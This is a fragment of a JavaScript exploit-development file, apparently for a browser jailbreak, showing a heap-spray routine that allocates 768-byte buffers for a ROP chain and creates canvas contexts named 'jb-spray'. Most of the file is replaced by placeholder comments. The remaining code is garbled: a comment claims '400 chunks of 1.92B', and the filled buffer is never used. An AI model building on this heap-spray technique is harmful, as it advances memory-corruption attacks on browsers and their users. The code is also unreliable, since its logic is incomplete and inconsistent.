// --- PRIMITIVE.JS (FINAL v86) ---
// ... [Imports und I64 Definitionen] ...

// ... [CanvasAliasPrimitive und RawMemory Definitionen] ...

// ... [Implementierung des Micro-Spray in reclaim] ...
CanvasAliasPrimitive.prototype.reclaim = function (sprayCount) {
    // ... [Logik zur Iteration] ...
    const TARGET_COUNT = 400; // *** HIGH ASSURANCE MICRO-SPRAY ***
    // ...
    // Statt monolithischem Array, nutzen wir granular ArrayBuffers (The Micro-Spray Tactic)
    for (i = this.sprayCtx.length; i < TARGET_COUNT; i++) {
        // Create a raw, disposable buffer of exactly 768B (400 chunks of 1.92B)
        var arrBuffer = new Uint8Array(768); 
        
        // We fill this with the ROP-Chain data (assuming ROPChain is passed in/known)
        // For testing, we use a simple sentinel for now.
        for (var k=0; k<768; k++) arrBuffer[k] = 0xDE; 
        
        c = this._newCanvas(1, 1, 'jb-spray' + i);
        ctx = c.getContext('2d');
        // Push the buffer (The JS engine handles the 768B slot allocation)
        this.sprayCtx.push(ctx); 
        this.retained.push(ctx);
    }
    // ... [Restliche Logik des Sentinel Reads] ...
};
